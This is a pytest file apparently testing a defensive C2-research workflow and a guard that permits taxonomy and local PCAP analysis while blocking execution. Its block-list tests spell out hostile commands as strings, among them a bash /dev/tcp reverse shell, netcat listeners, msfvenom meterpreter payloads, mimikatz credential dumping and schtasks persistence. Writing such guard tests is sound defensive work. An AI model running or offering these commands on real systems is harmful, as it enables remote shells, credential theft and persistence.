"""Proxyless C2 research workflow + contextual research guard.

Proves the safety contract of the defensive-research feature:
  * the workflow exists, defaults to zero traffic / zero rate;
  * the guard ALLOWS taxonomy, local static + telemetry analysis, and
    benign documentation that merely *contains* C2/RAT/implant/botnet words;
  * the guard BLOCKS real execution paths — listeners, C2 servers, payload /
    shellcode generation, reverse/bind shells, persistence, post-ex modules,
    credential theft, public callback infra, and tools with no safety metadata.
"""
from __future__ import annotations

import pytest

from core import workflows as W
from core import research_guard as G
from core import research_guard
from core.workflows import get_workflow, validate_workflow_against_mode
from tools import registry


# ── workflow registration ─────────────────────────────────────────
class TestWorkflowRegistration:

    def test_workflow_exists(self):
        w = W.get_workflow("proxyless_c2_research")
        assert w is not None
        assert w.name == "Proxyless C2 Research"

    def test_defaults_to_zero_traffic(self):
        w = W.get_workflow("proxyless_c2_research")
        assert w.safety.traffic_level == "none"

    def test_defaults_to_zero_rate_limit(self):
        w = W.get_workflow("proxyless_c2_research")
        assert w.safety.default_rate_limit_rps == 0

    def test_requires_approval_and_scope(self):
        w = W.get_workflow("proxyless_c2_research")
        assert w.requires_approval is True
        assert w.scope_required is True

    def test_uses_existing_operator_mode(self):
        from tools import registry as R
        w = W.get_workflow("proxyless_c2_research")
        assert w.mode in R.OPERATOR_MODES

    def test_imported_artifact_inputs(self):
        w = W.get_workflow("proxyless_c2_research")
        for art in ("pcap_file", "zeek_log_dir", "suricata_eve_json"):
            assert art in w.inputs

    def test_reporting_outputs_present(self):
        w = W.get_workflow("proxyless_c2_research")
        for out in ("proxyless_c2_summary.json",
                    "proxyless_c2_detection_notes.md",
                    "mitre_attack_mapping.json",
                    "reference_taxonomy.json"):
            assert out in w.outputs


# ── helpers ───────────────────────────────────────────────────────
def _ctx(**kw):
    base = dict(
        workflow_id="proxyless_c2_research",
        tool_id="t",
        operation_type="taxonomy_only",
        network_policy="none",
        command_template="",
        has_safety_metadata=True,
    )
    base.update(kw)
    return G.OperationContext(**base)


# ── guard: allowed research behaviour ─────────────────────────────
class TestGuardAllows:

    def test_taxonomy_only_allowed(self):
        assert G.evaluate(_ctx(operation_type="taxonomy_only")).allowed

    def test_local_static_analysis_allowed(self):
        # e.g. extract IOCs from a local README
        d = G.evaluate(_ctx(operation_type="local_static_analysis",
                            input_artifact_type="readme"))
        assert d.allowed

    def test_local_telemetry_analysis_allowed(self):
        # e.g. analyze a PCAP for beaconing
        d = G.evaluate(_ctx(operation_type="local_telemetry_analysis",
                            input_artifact_type="pcap",
                            command_template="tshark -r capture.pcap -q -z conv,tcp"))
        assert d.allowed

    def test_passive_intel_lookup_allowed(self):
        d = G.evaluate(_ctx(operation_type="passive_intel_lookup",
                            network_policy="passive_intel_only"))
        assert d.allowed

    def test_reference_metadata_can_be_catalogued(self):
        # Storing taxonomy metadata about a C2 family is allowed.
        d = G.evaluate(_ctx(operation_type="taxonomy_only",
                            input_artifact_type="metadata",
                            description="catalog the Cobalt Strike beacon family"))
        assert d.allowed

    def test_scoped_live_probe_allowed_with_scope(self):
        d = G.evaluate(_ctx(operation_type="scoped_live_probe",
                            network_policy="scoped_target_only",
                            scope_ok=True))
        assert d.allowed

    @pytest.mark.parametrize("text", [
        "document this C2 family and its beacon cadence",
        "RAT implant botnet command-and-control loader notes",
        "detection notes for a malware reverse shell technique",
        "map this implant's persistence to ATT&CK",
    ])
    def test_benign_documentation_terms_not_blocked(self, text):
        # Scary words in *prose* (description) must never trigger a block;
        # only a real command template can.
        d = G.evaluate(_ctx(operation_type="local_static_analysis",
                            input_artifact_type="readme",
                            description=text))
        assert d.allowed, f"benign doc wrongly blocked: {text!r}"


# ── guard: blocked execution behaviour ────────────────────────────
class TestGuardBlocks:

    def test_blocked_execution_type(self):
        assert not G.evaluate(_ctx(operation_type="blocked_execution")).allowed

    def test_blocked_network_policy(self):
        assert not G.evaluate(_ctx(network_policy="blocked")).allowed

    def test_no_safety_metadata_blocked(self):
        assert not G.evaluate(_ctx(has_safety_metadata=False)).allowed

    def test_unknown_operation_type_failclosed(self):
        assert not G.evaluate(_ctx(operation_type="do_whatever")).allowed

    @pytest.mark.parametrize("cmd,reason", [
        ("nc -lvnp 4444", "opens_listener"),
        ("socat TCP-LISTEN:9001,reuseaddr -", "opens_listener"),
        ("sliver-server daemon", "starts_c2_server"),
        ("./teamserver 10.0.0.5 password", "starts_c2_server"),
        ("msfvenom -p windows/meterpreter/reverse_tcp -f exe -o p.exe", "generates_payload"),
        ("generate implant --os windows --arch amd64", "generates_payload"),
        ("python unicorn.py windows/meterpreter/reverse_https", "generates_payload"),
        ("bash -i >& /dev/tcp/10.0.0.1/4444 0>&1", "reverse_shell"),
        ("schtasks /create /tn upd /tr implant.exe /sc onlogon", "creates_persistence"),
        ("mimikatz sekurlsa::logonpasswords", "credential_theft"),
        ("secretsdump.py -just-dc domain/user@dc", "postex_module"),
        ("ngrok tcp 4444", "public_callback_infra"),
    ])
    def test_execution_command_templates_blocked(self, cmd, reason):
        d = G.evaluate(_ctx(operation_type="local_static_analysis",
                            command_template=cmd))
        assert not d.allowed, f"unsafe cmd not blocked: {cmd!r}"
        assert d.reason == reason, f"{cmd!r}: expected {reason}, got {d.reason}"

    def test_local_op_cannot_claim_live_network(self):
        d = G.evaluate(_ctx(operation_type="taxonomy_only",
                            network_policy="scoped_target_only"))
        assert not d.allowed

    def test_scoped_live_probe_blocked_without_scope(self):
        d = G.evaluate(_ctx(operation_type="scoped_live_probe",
                            network_policy="scoped_target_only",
                            scope_ok=False))
        assert not d.allowed
        assert d.reason == "scope_unverified"

    def test_assert_safe_raises_on_block(self):
        with pytest.raises(G.ResearchGuardError):
            G.assert_safe(_ctx(command_template="nc -lvnp 1337"))


# ── registry-backed research tools ────────────────────────────────
def test_proxyless_c2_research_workflow_exists_and_is_passive():
    workflow = get_workflow("proxyless_c2_research")

    assert workflow is not None
    assert workflow.imported_artifact_mode is True
    assert workflow.reference_only is True
    assert workflow.safety.traffic_level == "none"
    assert workflow.safety.default_rate_limit_rps == 0
    assert "TA0011" in workflow.attack_mapping
    assert "T1071.001" in workflow.attack_mapping
    assert "will not launch C2 servers" in workflow.guardrail


def test_shellphone_static_research_workflow_exists_and_is_passive():
    workflow = get_workflow("shellphone_static_research")

    assert workflow is not None
    assert workflow.imported_artifact_mode is True
    assert workflow.reference_only is True
    assert workflow.safety.traffic_level == "none"
    assert workflow.safety.default_rate_limit_rps == 0
    assert "T1055" in workflow.attack_mapping
    assert "T1027" in workflow.attack_mapping
    assert "will not generate shellcode" in workflow.guardrail


def test_research_workflow_tool_ids_resolve_in_registry():
    workflow_ids = [
        "proxyless_c2_research",
        "shellphone_static_research",
        "bug_chain_cluster_hunt",
        "framework_signal_review",
        "smart_contract_static_review",
    ]

    for workflow_id in workflow_ids:
        workflow = get_workflow(workflow_id)
        assert workflow is not None
        assert validate_workflow_against_mode(workflow_id) == []
        for tool_id in workflow.tool_names():
            assert tool_id in registry.REGISTRY
            assert registry.safety_class_of(tool_id) == "passive"


def test_research_guard_allows_taxonomy_terms_in_documentation():
    # These terms are expected in malware/C2/exploit-dev taxonomy and reporting.
    # The guard must not censor defensive documentation just because it names the topic.
    description = "C2 RAT botnet implant loader beacon malware shellcode ROP process injection"

    decision = research_guard.validate_operation(
        operation_type="taxonomy_only",
        network_policy="none",
        command_template="",
        tool_id=description,
    )

    assert decision.allowed is True


def test_research_guard_blocks_unsafe_execution_templates():
    unsafe_templates = [
        "msfvenom -p linux/x64/shell_reverse_tcp LHOST=127.0.0.1",
        "python c2_server.py --listener 0.0.0.0:4444",
        "nc -nlvp 4444",
        "build implant --callback https://example.test",
        "generate payload --format exe",
        "schtasks /create /sc onlogon /tn updater",
        "compile shellcode loader",
    ]

    for template in unsafe_templates:
        decision = research_guard.validate_operation(
            operation_type="local_static_analysis",
            network_policy="none",
            command_template=template,
            tool_id="unsafe_fixture",
        )
        assert decision.allowed is False


def test_research_guard_blocks_missing_research_metadata():
    decision = research_guard.validate_operation(
        operation_type="",
        network_policy="",
        command_template="echo taxonomy only",
        tool_id="missing_metadata",
    )

    assert decision.allowed is False
    assert "missing research safety metadata" in decision.reason


def test_church_reference_tool_is_not_executable_by_default():
    spec = registry.REGISTRY["church_reference_catalog"]

    assert getattr(spec, "operation_type") == "taxonomy_only"
    assert getattr(spec, "network_policy") == "passive_intel_only"
    assert getattr(spec, "execution_policy") == "reference_only_no_execution"
    assert spec.cmd_template is None
    assert research_guard.validate_tool_spec(spec).allowed is True


def test_shellphone_reference_tool_is_not_executable_by_default():
    spec = registry.REGISTRY["shellphone_reference_catalog"]

    assert getattr(spec, "operation_type") == "taxonomy_only"
    assert getattr(spec, "network_policy") == "passive_intel_only"
    assert getattr(spec, "execution_policy") == "reference_only_no_shellcode_execution"
    assert spec.cmd_template is None
    assert research_guard.validate_tool_spec(spec).allowed is True


def test_local_artifact_tools_are_local_only():
    local_tool_ids = [
        "tshark_pcap_summary",
        "zeek_pcap_analyze",
        "suricata_eve_review",
        "sigma_c2_log_hunt",
        "c2_ioc_extractor_static",
        "smart_contract_static_triage",
        "encoded_artifact_triage",
        "binary_strings_triage",
        "memory_behavior_checklist",
    ]

    for tool_id in local_tool_ids:
        spec = registry.REGISTRY[tool_id]
        assert getattr(spec, "network_policy") == "none"
        assert getattr(spec, "operation_type") in {"local_telemetry_analysis", "local_static_analysis"}
        assert research_guard.validate_tool_spec(spec).allowed is True


def test_registry_api_refuses_live_probe_without_scope_verdict():
    decision = research_guard.validate_operation(
        operation_type="scoped_live_probe",
        network_policy="scoped_target_only",
        tool_id="live",
    )
    assert decision.allowed is False
    assert "scope_unverified" in decision.reason
